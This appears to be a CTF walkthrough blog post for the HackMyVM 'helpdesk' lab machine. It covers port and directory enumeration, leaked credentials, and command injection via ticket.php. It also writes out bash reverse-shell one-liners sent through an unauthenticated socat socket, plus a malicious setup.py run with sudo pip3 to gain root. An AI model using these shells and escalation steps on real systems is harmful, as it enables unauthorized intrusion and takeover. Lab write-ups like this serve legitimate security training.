---
date: 2025-09-01T09:16:16+08:00
title : 'HackMyVM-helpdesk'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -p- 192.168.31.94 --min-rate 5000 -oN nmapscan/ports
Starting Nmap 7.95 ( https://nmap.org ) at 2025-08-31 21:02 EDT
Nmap scan report for helpdesk (192.168.31.94)
Host is up (0.0063s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
MAC Address: 08:00:27:E5:04:39 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)

Nmap done: 1 IP address (1 host up) scanned in 10.50 seconds

$ gobuster dir -u http://192.168.31.94/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -x php,txt,html,zip

===============================================================
/index.php            (Status: 200) [Size: 1290]
/login.php            (Status: 200) [Size: 1819]
/javascript           (Status: 301) [Size: 240] [--> http://192.168.31.94/javascript/]
/helpdesk             (Status: 301) [Size: 238] [--> http://192.168.31.94/helpdesk/]
/ticket.php           (Status: 200) [Size: 204]
/panel.php            (Status: 302) [Size: 0] [--> login.php]
/debug.php            (Status: 200) [Size: 250]
/server-status        (Status: 403) [Size: 199]
```

获得了很多信息

我进行了下面的操作

使用 http://192.168.31.94/debug.php 页面给的 service_user:SuperSecretDev123! 凭据进行登录，无法登录

使用 admin 作为用户名 ，使用 xato 和 rockyou 等字典进行爆破

都没有效果

只能寻找其他路径

```text
$ ffuf -u 'http://192.168.31.94/ticket.php?FUZZ=whoami' -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -mc 200,301 -fs 204

        /'___\  /'___\           /'___\
       /\ \__/ /\ \__/  __  __  /\ \__/
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
         \ \_\   \ \_\  \ \____/  \ \_\
          \/_/    \/_/   \/___/    \/_/

       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://192.168.31.94/ticket.php?FUZZ=whoami
 :: Wordlist         : FUZZ: /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200,301
 :: Filter           : Response size: 204
________________________________________________

url                     [Status: 200, Size: 275, Words: 30, Lines: 5, Duration: 30ms]
```

![截图 1](assets/001.png)

![截图 2](assets/002.png)

```text
// Stored credentials
$stored_user = 'helpdesk';

// SHA-512 hash for password: ticketmaster
$stored_hash = '$6$ABC123$fLo2MacCV.XBQeRZtHWL2297q/fUBs/b8gOmvLGuiz7wDgl3MSWcOOSKnTbaNPoUMCmEpY1dlwuPKbAtIuoo6.';
```

![截图 3](assets/003.png)

![截图 4](assets/004.png)

```text
(remote) www-data@helpdesk:/home$ ls -la
total 16
drwxr-xr-x  4 root       root       4096 Aug 16 14:53 .
drwxr-xr-x 23 root       root       4096 Aug 16 15:58 ..
drwxr-x---  2 helpdesk   helpdesk   4096 Aug 16 15:49 helpdesk
drwxr-x---  4 mrmidnight mrmidnight 4096 Aug 16 15:16 mrmidnight
(remote) www-data@helpdesk:/home$ cat /etc/passwd | grep sh
root:x:0:0:root:/root:/bin/bash
fwupd-refresh:x:989:989:Firmware update daemon:/var/lib/fwupd:/usr/sbin/nologin
sshd:x:109:65534::/run/sshd:/usr/sbin/nologin
mrmidnight:x:1000:1000:MrMidnight:/home/mrmidnight:/bin/bash
helpdesk:x:1001:1001::/home/helpdesk:/bin/bash

(remote) www-data@helpdesk:/opt/helpdesk-socket$ cat serve.sh helpdesk.sock handler.sh
#!/bin/bash

SOCKET="/opt/helpdesk-socket/helpdesk.sock"

[ -e "$SOCKET" ] && rm "$SOCKET"

/usr/bin/socat -d -d UNIX-LISTEN:$SOCKET,fork,mode=777 EXEC:/opt/helpdesk-socket/handler.sh
cat: helpdesk.sock: No such device or address
#!/bin/bash
# Simple parser — executes anything sent over the socket (dangerous!)
read cmd
echo "[HelpDesk Automation] Executing: $cmd"
/bin/bash -c "$cmd"
```

![截图 5](assets/005.png)

![截图 6](assets/006.png)

![截图 7](assets/007.png)

![截图 8](assets/008.png)

```text
(remote) www-data@helpdesk:/var/www/html$ socat - UNIX-CONNECT:/opt/helpdesk-socket/helpdesk.sock
bash -i >& /dev/tcp/192.168.31.187/6666 0>&1
[HelpDesk Automation] Executing: bash -i >& /dev/tcp/192.168.31.187/6666 0>&1

(remote) helpdesk@helpdesk:/$ id
uid=1001(helpdesk) gid=1001(helpdesk) groups=1001(helpdesk)

(remote) helpdesk@helpdesk:/home/helpdesk$ cat user.txt
flag{ticket_approved_by_thedesk}

(remote) helpdesk@helpdesk:/home/helpdesk$ mkdir exploit
(remote) helpdesk@helpdesk:/home/helpdesk$ cd exploit
(remote) helpdesk@helpdesk:/home/helpdesk/exploit$ echo 'import subprocess; from setuptools import setup; setup(name="exploit"); subprocess.call(["bash", "-c", "bash -i >& /dev/tcp/192.168.31.187/9999 0>&1"])' > setup.py
(remote) helpdesk@helpdesk:/home/helpdesk/exploit$ sudo /usr/bin/pip3 install --break-system-packages .
Processing /home/helpdesk/exploit
  Preparing metadata (setup.py) ... -

(remote) root@helpdesk:/home/helpdesk/exploit# id
uid=0(root) gid=0(root) groups=0(root)

(remote) root@helpdesk:/root# cat root.txt
flag{request_has_been_escalated}
```
